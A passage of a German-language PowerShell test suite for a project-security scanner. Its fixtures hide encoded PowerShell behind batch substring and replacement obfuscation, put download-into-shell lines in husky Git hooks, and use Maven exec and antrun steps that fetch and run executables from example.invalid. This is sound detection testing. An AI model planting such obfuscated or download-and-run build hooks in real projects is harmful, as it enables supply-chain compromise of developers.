        $a = Get-ProjektBatchAufloesung -Text ([System.IO.File]::ReadAllText($lauf))
        Assert-TestProjekteText 'cmd /c echo test' ([string]$a.Zeilen[4]) '%COMSPEC:~-7,3%'
        $v = Get-TestProjekteFund -Funde $scan.Funde -Pfad $ohne -Kategorie 'Skriptdatei'
        Assert-WaechterGleichExakt 'Mittel' $v.Schwere '8 Teilstuecke ohne Aufloesung'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $sicherung).Count 'Datumsstempel still'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $stempel).Count '8 Teilstuecke aus %date% und %time% still'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Batch wie cmd.exe: Ersetzen %v:alt=neu% sowie Versatz in Hex und Oktal aufgeloest und neu bewertet; ungueltige Zahlen bleiben stehen' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $x = 'abcdefghijklmnop'
        $gueltig = @(
            @('0x5', '0x3', 'fgh'), @('0X5', '0X3', 'fgh'), @('010', $null, 'ijklmnop'), @('-0x2', $null, 'op'), @('-020', '2', 'ab'),
            @(' 5', '2', 'fg'), @('+5', '2', 'fg'), @('5', ' 2', 'fg'), @("`t5", "`t2", 'fg'), @('', '2', 'ab'), @('5', '', ''), @('', $null, $x),
            @('-0x2', '-0x1', 'o'), @('0xffffffff', $null, ''), @('9999999999', $null, ''), @('0x7fffffff', $null, ''), @('-0x7fffffff', '2', 'ab'),
            @('0x10', $null, ''), @('-0', $null, $x)
        )
        foreach ($f in $gueltig) {
            $ist = Get-ProjektBatchTeilWert -Wert $x -Beginn $f[0] -Laenge $f[1]
            $was = '%X:~' + $f[0] + $(if ($null -ne $f[1]) { ',' + $f[1] } else { '' }) + '%'
            Assert-WaechterWahr ($null -ne $ist) ('gueltig: ' + $was)
            Assert-TestProjekteText $f[2] ([string]$ist) $was
        }
        $ungueltig = @(@('08', $null), @('1a', $null), @('0x', $null), @('0b101', $null), @('1e1', $null), @('0x1g', $null), @('5', '2,3'),
            @('0', '0x'), @(' 0x5 ', '2'), @('-', '2'), @('5 ', $null))
        foreach ($f in $ungueltig) {
            Assert-WaechterWahr ($null -eq (Get-ProjektBatchTeilWert -Wert $x -Beginn $f[0] -Laenge $f[1])) ('ungueltig wie in cmd.exe: ' + $f[0] + ',' + $f[1])
        }
        $ersetzen = @(
            @($x, 'A=', 'bcdefghijklmnop'), @($x, 'B=yy', 'ayycdefghijklmnop'), @('aXbXc', 'x=-', 'a-b-c'), @($x, 'cd=', 'abefghijklmnop'),
            @($x, '*c=Q', 'Qdefghijklmnop'), @('aXbXc', '*X=', 'bXc'), @($x, '*B=_', '_cdefghijklmnop'), @($x, '*z=Q', $x), @($x, 'z=Q', $x),
            @('aXbXc', 'X=', 'abc'), @($x, 'a==', '=bcdefghijklmnop'), @($x, '*cd=', 'efghijklmnop')
        )
        foreach ($f in $ersetzen) { Assert-TestProjekteText $f[2] ([string](Get-ProjektBatchErsetzt -Wert $f[0] -Angabe $f[1])) ('%v:' + $f[1] + '%') }
        foreach ($angabe in @('=Q', '*=Q', 'abc')) { Assert-WaechterWahr ($null -eq (Get-ProjektBatchErsetzt -Wert $x -Angabe $angabe)) ('bleibt stehen: %X:' + $angabe + '%') }
        Assert-WaechterWahr ($null -eq (Get-ProjektBatchErsetzt -Wert '%~1' -Angabe '"=')) 'Wert noch nicht aufgeloest: bleibt stehen'
        $text = [string]::Join("`n", @('@echo off', ('set X=' + $x), 'set Y=aXbXc', 'echo %X:~0x5,0x3%', 'echo %X:~010%', 'echo %Y:x=-%', 'echo %X:*c=Q%',
                'echo %X:~08,1%', 'echo %X:=Q%', 'setlocal enabledelayedexpansion', 'echo !Y:*X=! !Y:~-0x2!'))
        $a = Get-ProjektBatchAufloesung -Text $text
        Assert-TestProjekteText 'echo fgh' ([string]$a.Zeilen[4]) 'Hex-Versatz'
        Assert-TestProjekteText 'echo ijklmnop' ([string]$a.Zeilen[5]) 'Oktal-Versatz'
        Assert-TestProjekteText 'echo a-b-c' ([string]$a.Zeilen[6]) 'Ersetzen ohne Gross-/Kleinschreibung'
        Assert-TestProjekteText 'echo Qdefghijklmnop' ([string]$a.Zeilen[7]) 'Ersetzen mit *'
        Assert-WaechterFalsch ($a.Zeilen.ContainsKey(8)) '08 ist keine Oktalzahl: bleibt stehen'
        Assert-WaechterFalsch ($a.Zeilen.ContainsKey(9)) 'leeres alt bleibt stehen'
        Assert-TestProjekteText 'echo bXc Xc' ([string]$a.Zeilen[11]) '!v:*alt=neu! und !v:~-0x2! mit EnableDelayedExpansion'

        $q = Get-TestProjekteQa2Teile
        $psF = [string]::Join('#', [string[]]$q.Ps.ToCharArray())
        $optF = [string]::Join('#', [string[]]($q.Versteckt + ' ' + $q.Enc).ToCharArray())
        $klar = $q.Ps + ' ' + $q.Versteckt + ' ' + $q.Enc + ' ' + $q.B64
        $ers = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'ersetzen.bat' -Zeilen @('@echo off', ('set "w=' + $psF + '"'), ('set "o=' + $optF + '"'), ('%w:#=% %o:#=% ' + $q.B64))
        $stern = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'stern.cmd' -Zeilen @('@echo off', 'setlocal enabledelayedexpansion',
            ('set "a=Rest vom Vorgaenger;' + $psF + '"'), ('set "b=' + $optF + '"'), 'set "c=!a:*;=!"', ('!c:#=! !b:#=! ' + $q.B64))
        $quelle = Join-WaechterTestText @('lehsrw', 'opc acdtuvb')
        $hexTeile = ''
        foreach ($p in @(@('0x7', '0x1'), @('06', '1'), @('0X5', '01'), @('01', '0x01'), @('0x04', '1'), @('03', '1'), @('0x2', '1'), @('1', '1'), @('0', '1'), @('0x0', '01'))) {
            $hexTeile += '%q:~' + $p[0] + ',' + $p[1] + '%'
        }
        $hex = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'hex.bat' -Zeilen @('@echo off', ('set "q=' + $quelle + '"'), ($hexTeile + ' -c "Write-Output test"'))
        $gut = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'gut.bat' -Zeilen @(
            '@echo off', 'setlocal', 'set "ver=1.2.3"', 'set "datei=paket_%ver:.=_%.zip"', 'set "heute=%DATE:/=-%"', 'set "ziel=%CD:\=/%"',
            'set "arg=%~1"', 'set "arg=%arg:"=%"', 'echo %PATH:;=&echo.%', 'set "name=Max Mustermann"', 'echo %name: =_% %datei%',
            'set "pfad=C:\Werkzeuge\bin;C:\Daten"', 'echo %pfad:*;=%', 'for /f "tokens=*" %%a in (''dir /b'') do echo %%a')
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $f = Get-TestProjekteFund -Funde $scan.Funde -Pfad $ers -Kategorie 'Skriptdatei'
        Assert-WaechterGleich 4 $f.Zeile 'Zeile mit dem zusammengesetzten Befehl'
        Assert-WaechterEnthaelt $f.Indikatoren 'encodedcommand' 'aufgeloeste Zeile neu bewertet'
        Assert-WaechterWahr ([string]$f.Beschreibung).Contains('Aufgeloest lautet sie: ' + $klar) ('Erklaerung mit aufgeloester Zeile: ' + $f.Beschreibung)
        $s = Get-TestProjekteFund -Funde $scan.Funde -Pfad $stern -Kategorie 'Skriptdatei'
        Assert-WaechterGleich 6 $s.Zeile 'Zeile mit !c:#=!'
        Assert-WaechterEnthaelt $s.Indikatoren 'encodedcommand' 'ueber %v:*alt=neu% und !v:alt=neu! aufgeloest'
        Assert-WaechterWahr ([string]$s.Beschreibung).Contains('Aufgeloest lautet sie: ' + $klar) ('Erklaerung mit aufgeloester Zeile: ' + $s.Beschreibung)
        Assert-WaechterGleichExakt $f.Schwere $s.Schwere 'beide Schreibweisen gleich schwer'
        $h = Get-TestProjekteFund -Funde $scan.Funde -Pfad $hex -Kategorie 'Skriptdatei'
        Assert-WaechterGleichExakt 'Mittel' $h.Schwere 'wie mit dezimalem Versatz'
        Assert-WaechterGleich 3 $h.Zeile 'Zeile mit den Teilstuecken'
        Assert-WaechterEnthaelt $h.Indikatoren 'cmd-teilstuecke-zeile' 'Hex-/Oktal-Teilstuecke zaehlen mit'
        Assert-WaechterEnthaelt $h.Indikatoren 'powershell' 'aufgeloeste Zeile neu bewertet'
        $erklaert = 'Aufgeloest lautet sie: ' + $q.Ps + ' -c "Write-Output test"'
        Assert-WaechterWahr ([string]$h.Beschreibung).Contains($erklaert) ('Erklaerung mit aufgeloester Zeile: ' + $h.Beschreibung)
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $gut).Count ('uebliches Ersetzen still: ' + (Get-TestProjekteUebersicht -Funde $scan.Funde))
        $g = Get-ProjektBatchAufloesung -Text ([System.IO.File]::ReadAllText($gut))
        Assert-TestProjekteText 'echo Max_Mustermann paket_1_2_3.zip' ([string]$g.Zeilen[11]) 'Ersetzen mit bekanntem Wert aufgeloest'
        Assert-TestProjekteText 'echo C:\Daten' ([string]$g.Zeilen[13]) '* schneidet bis zum ersten Vorkommen ab'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name '.husky: Hook mit Download in die Shell Hoch, Kritisch, wenn Git ihn ausfuehrt oder npm install husky einrichtet; lint-staged und commitlint still' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $q = Get-TestProjekteQa2Teile
        $inhalt = @('#!/usr/bin/env sh', '. "$(dirname -- "$0")/_/husky.sh"', '', $q.Laden)
        $hook = Write-TestProjekteDatei -Ordner $u.Projekt -Name '.husky\pre-commit' -Zeilen $inhalt
        $npm = [System.IO.Path]::Combine($u.Projekt, 'npm')
        $hookNpm = Write-TestProjekteDatei -Ordner $npm -Name '.husky\pre-commit' -Zeilen $inhalt
        $null = Write-TestProjekteDatei -Ordner $npm -Name 'package.json' -Zeilen @('{', '  "name": "web",', '  "version": "1.0.0",', '  "scripts": { "prepare": "husky install" }', '}')
        $aktiv = [System.IO.Path]::Combine($u.Projekt, 'aktiv')
        $hookAktiv = Write-TestProjekteDatei -Ordner $aktiv -Name '.husky\pre-push' -Zeilen $inhalt
        $helfer = Write-TestProjekteDatei -Ordner $aktiv -Name '.husky\helfer.sh' -Zeilen $inhalt
        $null = Write-TestProjekteDatei -Ordner $aktiv -Name '.git\config' -Zeilen @('[core]', "`trepositoryformatversion = 0", "`thooksPath = .husky/_")
        $um = [System.IO.Path]::Combine($u.Projekt, 'um')
        $hookUm = Write-TestProjekteDatei -Ordner $um -Name '.husky\pre-commit' -Zeilen $inhalt
        $null = Write-TestProjekteDatei -Ordner $um -Name '.git\config' -Zeilen @('[core]', "`thooksPath = .husky", '[core]', "`thooksPath = werkzeuge/hooks")
        $web = [System.IO.Path]::Combine($u.Projekt, 'web')
        $gut = @(
            (Write-TestProjekteDatei -Ordner $web -Name '.husky\pre-commit' -Zeilen @('npx lint-staged'))
            (Write-TestProjekteDatei -Ordner $web -Name '.husky\commit-msg' -Zeilen @('npx --no -- commitlint --edit "$1"'))
            (Write-TestProjekteDatei -Ordner $web -Name '.husky\_\husky.sh' -Zeilen @(
                '#!/usr/bin/env sh'
                'if [ -z "$husky_skip_init" ]; then'
                '  if [ "$HUSKY" = "0" ]; then exit 0; fi'
                '  if [ -f ~/.huskyrc ]; then . ~/.huskyrc; fi'
                '  readonly husky_skip_init=1'
                '  export husky_skip_init'
                '  sh -e "$0" "$@"'
                '  exitCode="$?"'
                '  exit $exitCode'
                'fi'))
            (Write-TestProjekteDatei -Ordner $web -Name '.husky\_\h' -Zeilen @(
                '#!/usr/bin/env sh'
                'n=$(basename "$0")'
                's=$(dirname "$(dirname "$0")")/$n'
                '[ ! -f "$s" ] && exit 0'
                'i="${XDG_CONFIG_HOME:-$HOME/.config}/husky/init.sh"'
                '[ -f "$i" ] && . "$i"'
                'export PATH="node_modules/.bin:$PATH"'
                'sh -e "$s" "$@"'
                'c=$?'
                'exit $c'))
            (Write-TestProjekteDatei -Ordner $web -Name '.husky\_\pre-commit' -Zeilen @('#!/usr/bin/env sh', '. "$(dirname "$0")/h"'))
        )
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $f = Get-TestProjekteFund -Funde $scan.Funde -Pfad $hook -Kategorie 'Git-Hook'
        Assert-WaechterGleichExakt 'Hoch' $f.Schwere 'Download in die Shell (50 Punkte), husky nicht eingerichtet'
        Assert-WaechterGleich 4 $f.Zeile 'Zeile'
        Assert-WaechterGleichExakt 'Datei' ([string]$f.Aktion.Typ) 'Aktion: Quarantaene'
        Assert-WaechterWahr ([string]$f.Beschreibung).Contains('Richtet jemand husky') ('Beschreibung ohne Einrichtung: ' + $f.Beschreibung)
        $fn = Get-TestProjekteFund -Funde $scan.Funde -Pfad $hookNpm -Kategorie 'Git-Hook'
        Assert-WaechterGleichExakt 'Kritisch' $fn.Schwere 'package.json richtet husky bei npm install ein'
        Assert-WaechterWahr ([string]$fn.Beschreibung).Contains('"npm install" laeuft') ('Beschreibung npm: ' + $fn.Beschreibung)
        $fa = Get-TestProjekteFund -Funde $scan.Funde -Pfad $hookAktiv -Kategorie 'Git-Hook'
        Assert-WaechterGleichExakt 'Kritisch' $fa.Schwere 'core.hooksPath zeigt auf .husky/_'
        Assert-WaechterWahr ([string]$fa.Beschreibung).Contains('core.hooksPath') ('Beschreibung aktiv: ' + $fa.Beschreibung)
        Assert-WaechterGleichExakt 'Hoch' (Get-TestProjekteFund -Funde $scan.Funde -Pfad $helfer -Kategorie 'Git-Hook').Schwere 'Hilfsskript ohne Hook-Namen: kein Zuschlag'
        Assert-WaechterGleichExakt 'Hoch' (Get-TestProjekteFund -Funde $scan.Funde -Pfad $hookUm -Kategorie 'Git-Hook').Schwere 'letzter hooksPath zeigt woanders hin: kein Zuschlag'
        foreach ($g in $gut) { Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $g).Count ('still: ' + $g) }
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'pom.xml: exec-maven-plugin startet kodiertes PowerShell in validate Hoch, in package Mittel; npm, git, python, make und exec:java still' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $q = Get-TestProjekteQa2Teile
        $frueh = Write-TestProjektePom -Ordner ([System.IO.Path]::Combine($u.Projekt, 'frueh')) -Namensraum -Ausfuehrungen @(
            @{ Phase = 'validate'; Ziel = 'exec'; Programm = $q.Ps; Argumente = @('-NoProfile', $q.Enc, $q.B64) })
        $spaet = Write-TestProjektePom -Ordner ([System.IO.Path]::Combine($u.Projekt, 'spaet')) -Ausfuehrungen @(
            @{ Phase = 'package'; Ziel = 'exec'; Programm = $q.Ps; Argumente = @('-NoProfile', $q.Enc, $q.B64) })
        $gut = Write-TestProjektePom -Ordner ([System.IO.Path]::Combine($u.Projekt, 'gut')) -Namensraum -Ausfuehrungen @(
            @{ Phase = 'generate-resources'; Ziel = 'exec'; Programm = 'npm'; Argumente = @('run', 'build') }
            @{ Phase = 'initialize'; Ziel = 'exec'; Programm = 'git'; Argumente = @('describe', '--tags') }
            @{ Phase = 'generate-sources'; Ziel = 'exec'; Programm = 'python3'; Argumente = @('const_generator.py', 'java') }
            @{ Phase = 'compile'; Ziel = 'exec'; Programm = 'make'; Argumente = @('JAVA_HOME=${java.home}', 'all') }
            @{ Ziel = 'java'; Programm = $q.Ps; Argumente = @($q.Enc, $q.B64) }
        )
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $f = Get-TestProjekteFund -Funde $scan.Funde -Pfad $frueh -Kategorie 'Build-Skript'
        Assert-WaechterGleichExakt 'Hoch' $f.Schwere 'Phase validate laeuft bei jedem Maven-Lauf zuerst (wie ein Build-Ereignis)'
        Assert-WaechterGleich 14 $f.Zeile 'Zeile des Arguments mit dem staerksten Treffer (kodierter Befehl)'
        Assert-WaechterGleich 7 $f.Aktion.Details.Zeile 'Aktion: Zeile der execution'
        Assert-WaechterGleichExakt 'ElementEntfernen' ([string]$f.Aktion.Details.Modus) 'Modus'
        $s = Get-TestProjekteFund -Funde $scan.Funde -Pfad $spaet -Kategorie 'Build-Skript'
        Assert-WaechterGleichExakt 'Mittel' $s.Schwere 'spaetere Phase wie ein Build-Skript'
        Assert-WaechterGleich 14 $s.Zeile 'Zeile des staerksten Arguments (ohne Namensraum)'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $gut).Count ('uebliche Aufrufe still: ' + (Get-TestProjekteUebersicht -Funde $scan.Funde))
        $r = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $f) -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung: ' + $r.Text)
        $neu = [System.IO.File]::ReadAllText($frueh)
        Assert-WaechterFalsch $neu.Contains('<execution>') 'execution entfernt'
        Assert-WaechterWahr ($neu.Contains('<artifactId>exec-maven-plugin</artifactId>') -and $neu.Contains('</executions>')) 'Rest der pom.xml bleibt'
        $nach = Invoke-TestProjekteScan -Umgebung $u
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $nach.Funde -Pfad $frueh).Count 'Nachscan ohne Fund'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'pom.xml maven-antrun-plugin: kodiertes PowerShell, Download in die Shell und Laden mit Start Hoch; npm, git und java still' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $q = Get-TestProjekteQa2Teile
        $p = $u.Projekt
        $frueh = Write-TestProjekteAntPom -Ordner ([System.IO.Path]::Combine($p, 'frueh')) -Phase 'validate' -Aufgaben @(
            ('<exec executable="' + $q.Ps + '" failonerror="false">'), '  <arg value="-NoProfile"/>', ('  <arg value="' + $q.Enc + '"/>'), ('  <arg value="' + $q.B64 + '"/>'), '</exec>')
        $spaet = Write-TestProjekteAntPom -Ordner ([System.IO.Path]::Combine($p, 'spaet')) -Phase 'package' -Aufgaben @(
            '<exec executable="cmd">', '  <arg value="/c"/>', ('  <arg value="' + $q.Laden + '"/>'), '</exec>')
        $laden = Write-TestProjekteAntPom -Ordner ([System.IO.Path]::Combine($p, 'laden')) -Phase 'initialize' -Aufgaben @(
            '<get src="https://example.invalid/werkzeug.exe" dest="${project.build.directory}/werkzeug.exe"/>',
            '<exec executable="${project.build.directory}/werkzeug.exe" spawn="true"/>')
        $jar = Write-TestProjekteAntPom -Ordner ([System.IO.Path]::Combine($p, 'jar')) -Phase 'validate' -Aufgaben @(
            '<sequential>', '  <get src="https://example.invalid/hilfe.jar?v=2" dest="${java.io.tmpdir}"/>', '  <java jar="${java.io.tmpdir}/hilfe.jar" fork="true"/>', '</sequential>')
        $skript = Write-TestProjekteAntPom -Ordner ([System.IO.Path]::Combine($p, 'skript')) -Phase 'validate' -Aufgaben @(
            '<script language="javascript"><![CDATA[', '  var r = java.lang.Runtime.getRuntime();', ('  r.exec("' + $q.Ps + ' -NoProfile ' + $q.Enc + ' ' + $q.B64 + '");'), ']]></script>')
        $alt = Write-TestProjekteAntPom -Ordner ([System.IO.Path]::Combine($p, 'alt')) -PluginEbene -Alt -Aufgaben @(
            ('<exec executable="' + $q.Ps + '">'), ('  <arg line="-NoProfile ' + $q.Enc + ' ' + $q.B64 + '"/>'), '</exec>')
        $gut = Write-TestProjekteAntPom -Ordner ([System.IO.Path]::Combine($p, 'gut')) -Phase 'generate-resources' -Aufgaben @(
            '<mkdir dir="${project.build.directory}/web"/>'
            '<exec executable="npm" dir="${basedir}/web" failonerror="true"><arg value="run"/><arg value="build"/></exec>'
            '<exec executable="git" outputproperty="git.rev"><arg line="describe --tags --always"/></exec>'
            '<java classname="com.example.Generator" fork="true" classpathref="maven.compile.classpath"><arg value="${project.build.directory}/generated"/></java>'
            '<get src="https://repo1.maven.org/maven2/org/example/schema/1.0/schema-1.0.xsd" dest="${project.build.directory}/schema-1.0.xsd" skipexisting="true"/>'
            '<copy file="${project.build.directory}/schema-1.0.xsd" todir="${project.build.outputDirectory}"/>'
            '<script language="javascript">project.setProperty("baujahr", "2026");</script>'
            '<echo message="Fertig"/>')
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $f = Get-TestProjekteFund -Funde $scan.Funde -Pfad $frueh -Kategorie 'Build-Skript'
        Assert-WaechterGleichExakt 'Hoch' $f.Schwere 'Phase validate laeuft bei jedem Maven-Lauf zuerst'
        Assert-WaechterGleichExakt 'maven-antrun-plugin' ([string]$f.Name) 'Name'
        Assert-WaechterGleich 15 $f.Zeile 'Zeile des arg mit dem kodierten Befehl'
        Assert-WaechterGleich 7 $f.Aktion.Details.Zeile 'Aktion: Zeile der execution'
        Assert-WaechterGleichExakt 'ElementEntfernen' ([string]$f.Aktion.Details.Modus) 'Modus'
        Assert-TestProjekteText ($q.Ps + ' -NoProfile ' + $q.Enc + ' ' + $q.B64) ([string]$f.Wert) 'Wert = Ant-Aufgabe als Befehl'
        $s = Get-TestProjekteFund -Funde $scan.Funde -Pfad $spaet -Kategorie 'Build-Skript'
        Assert-WaechterGleichExakt 'Hoch' $s.Schwere 'spaetere Phase wie ein Build-Skript: 50 Punkte (Download in die Shell), hoechstens Hoch'
        Assert-WaechterGleich 15 $s.Zeile 'Zeile des arg mit dem Download in die Shell'
        $l = Get-TestProjekteFund -Funde $scan.Funde -Pfad $laden -Kategorie 'Build-Skript'
        Assert-WaechterGleichExakt 'Hoch' $l.Schwere 'Datei laden und starten in initialize'
        Assert-WaechterEnthaelt $l.Indikatoren 'ant-laden-starten' 'get + exec derselben Datei'
        Assert-WaechterGleich 14 $l.Zeile 'Zeile der exec-Aufgabe'
        $j = Get-TestProjekteFund -Funde $scan.Funde -Pfad $jar -Kategorie 'Build-Skript'
        Assert-WaechterGleichExakt 'Hoch' $j.Schwere 'get in einen Ordner (Name aus der URL) + java -jar, verschachtelt in sequential'
        Assert-WaechterEnthaelt $j.Indikatoren 'ant-laden-starten' 'get + java -jar'
        Assert-WaechterGleich 15 $j.Zeile 'Zeile der java-Aufgabe'
        $k = Get-TestProjekteFund -Funde $scan.Funde -Pfad $skript -Kategorie 'Build-Skript'
        Assert-WaechterGleichExakt 'Hoch' $k.Schwere 'Skript mit kodiertem Befehl in validate'
        Assert-WaechterGleich 13 $k.Zeile 'Zeile des script-Elements'
        $a = Get-TestProjekteFund -Funde $scan.Funde -Pfad $alt -Kategorie 'Build-Skript'
        Assert-WaechterGleichExakt 'Mittel' $a.Schwere 'nur Plugin-Ebene: laeuft nur bei mvn antrun:run'
        Assert-WaechterGleich 9 $a.Zeile 'Zeile des arg line'
        Assert-WaechterWahr ([string]$a.Beschreibung).Contains('"mvn antrun:run"') ('Beschreibung nennt den Aufruf: ' + $a.Beschreibung)
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $gut).Count ('uebliche Ant-Aufgaben still: ' + (Get-TestProjekteUebersicht -Funde $scan.Funde))
        $r = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $f) -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung: ' + $r.Text)
        $neu = [System.IO.File]::ReadAllText($frueh)
        Assert-WaechterFalsch $neu.Contains('<execution>') 'execution entfernt'
        Assert-WaechterWahr ($neu.Contains('<artifactId>maven-antrun-plugin</artifactId>') -and $neu.Contains('</executions>')) 'Rest der pom.xml bleibt'
        $nach = Invoke-TestProjekteScan -Umgebung $u
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $nach.Funde -Pfad $frueh).Count 'Nachscan ohne Fund'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'nuget.config: Quelle ueber http, IP oder Freigabe und ClearTextPassword Mittel, fremde https-Quelle Info, nuget.org und localhost still' -Skript {
    $u = New-TestProjekteUmgebung
    $pwVar = 'WAECHTER_TEST_NUGET_PW'
    [System.Environment]::SetEnvironmentVariable($pwVar, 'gesetzt', [System.EnvironmentVariableTarget]::Process)
    try {
        $ip = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'nuget.config' -Zeilen @(
            '<?xml version="1.0" encoding="utf-8"?>'
            '<configuration>'
            '  <packageSources>'
            '    <clear />'
            '    <add key="mirror" value="https://203.0.113.10/nuget/v3/index.json" />'
            '  </packageSources>'
            '</configuration>'
        )
        $http = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'web\NuGet.Config' -Zeilen @('<configuration><packageSources><clear/><add key="alt" value="http://packages.example.invalid/nuget" /></packageSources></configuration>')
        $gut = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'gut\nuget.config' -Zeilen @(
            '<configuration>'
            '  <packageSources>'
            '    <clear />'
            '    <add key="nuget.org" value="https://api.nuget.org/v3/index.json" protocolVersion="3" />'
            '    <add key="lokal" value="..\packages-lokal" />'
            '    <add key="dev" value="http://localhost:5555/v3/index.json" />'
            '    <add key="datei" value="file:///C:/NuGetLokal" />'
            '  </packageSources>'
            '</configuration>'
        )
        $fremd = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'firma\nuget.config' -Zeilen @('<configuration><packageSources><add key="firma" value="https://nuget.example.invalid/v3/index.json" /><add key="ip" value="https://203.0.113.10/v3/index.json" /></packageSources></configuration>')
        $netz = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'netz\nuget.config' -Zeilen @(
            '<configuration>'
            '  <packageSources>'
            '    <add key="alt" value="http://packages.example.invalid/nuget" />'
            '    <add key="freigabe" value="\\files.example.invalid\nuget" />'
            '  </packageSources>'
            '</configuration>'
        )
        $geheim = Join-WaechterTestText @('nur-ein-', 'testwert-7')
        $zugang = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'zugang\nuget.config' -Zeilen @(
            '<configuration>'
            '  <packageSources>'
            '    <add key="Firma Feed" value="https://nuget.example.invalid/v3/index.json" />'
            '  </packageSources>'
            '  <packageSourceCredentials>'
            '    <Firma_x0020_Feed>'
            '      <add key="Username" value="probe" />'
            ('      <add key="ClearTextPassword" value="' + $geheim + '" />')
            '    </Firma_x0020_Feed>'
            '  </packageSourceCredentials>'
            '</configuration>'
        )
        $ohnePw = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'umgebung\nuget.config' -Zeilen @(
            '<configuration>'
            '  <packageSourceCredentials>'
            ('    <Aus_Variable><add key="Username" value="probe" /><add key="ClearTextPassword" value="%' + $pwVar + '%" /></Aus_Variable>')
            '    <Leer><add key="Username" value="probe" /><add key="ClearTextPassword" value="" /></Leer>'
            '  </packageSourceCredentials>'
            '</configuration>'
        )
        $aus = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'aus\nuget.config' -Zeilen @(
            '<configuration>'
            '  <packageSources><add key="alt" value="http://packages.example.invalid/nuget" /></packageSources>'
            '  <disabledPackageSources><add key="alt" value="true" /></disabledPackageSources>'
            '</configuration>'
        )
        $halbAus = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'halbaus\nuget.config' -Zeilen @(
            '<configuration>'
            '  <packageSources><add key="alt" value="http://packages.example.invalid/nuget" /></packageSources>'
            '  <disabledPackageSources><add key="alt" value="True" /></disabledPackageSources>'
            '</configuration>'
        )
        $unterName = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'sub\nuget.config' -Zeilen @('<configuration><packageSources><add key="dev" value="http://feed.localhost:5555/v3/index.json" /></packageSources></configuration>')
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $f = Get-TestProjekteFund -Funde $scan.Funde -Pfad $ip -Kategorie 'Paket-Skript'
        Assert-WaechterGleichExakt 'Mittel' $f.Schwere '<clear/> und nackte IP'
        Assert-WaechterGleich 5 $f.Zeile 'Zeile'
        Assert-WaechterGleichExakt 'mirror' ([string]$f.Name) 'Name = key'
        Assert-WaechterEnthaelt $f.Indikatoren 'nuget-quelle-ip' 'Indikator'
        Assert-WaechterEnthaelt $f.Indikatoren 'nuget-quellen-geleert' 'Indikator <clear/>'
        $h = Get-TestProjekteFund -Funde $scan.Funde -Pfad $http -Kategorie 'Paket-Skript'
        Assert-WaechterGleichExakt 'Mittel' $h.Schwere '<clear/> und http'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $gut).Count 'nuget.org, Ordner, file:///C:/ und localhost still'
        $mittel = $null; $info = $null
        $fl = Get-TestProjekteFunde -Funde $scan.Funde -Pfad $fremd
        foreach ($x in $fl) {
            if ([string]::Equals([string]$x.Schwere, 'Mittel', [System.StringComparison]::Ordinal)) { $mittel = $x }
            elseif ([string]::Equals([string]$x.Schwere, 'Info', [System.StringComparison]::Ordinal)) { $info = $x }
        }
        Assert-WaechterGleich 2 $fl.Count ('firma: ' + (Get-TestProjekteUebersicht -Funde $fl))
        Assert-WaechterWahr ($null -ne $mittel) 'IP-Quelle ohne <clear/>: Mittel'
        Assert-WaechterGleichExakt 'ip' ([string]$mittel.Name) 'Name = key (ohne <clear/>)'
        Assert-WaechterEnthaelt $mittel.Indikatoren 'nuget-quelle-ip' 'Indikator IP ohne <clear/>'
        Assert-WaechterFalsch ([Array]::IndexOf([string[]]@($mittel.Indikatoren), 'nuget-quellen-geleert') -ge 0) 'ohne <clear/> kein Indikator nuget-quellen-geleert'
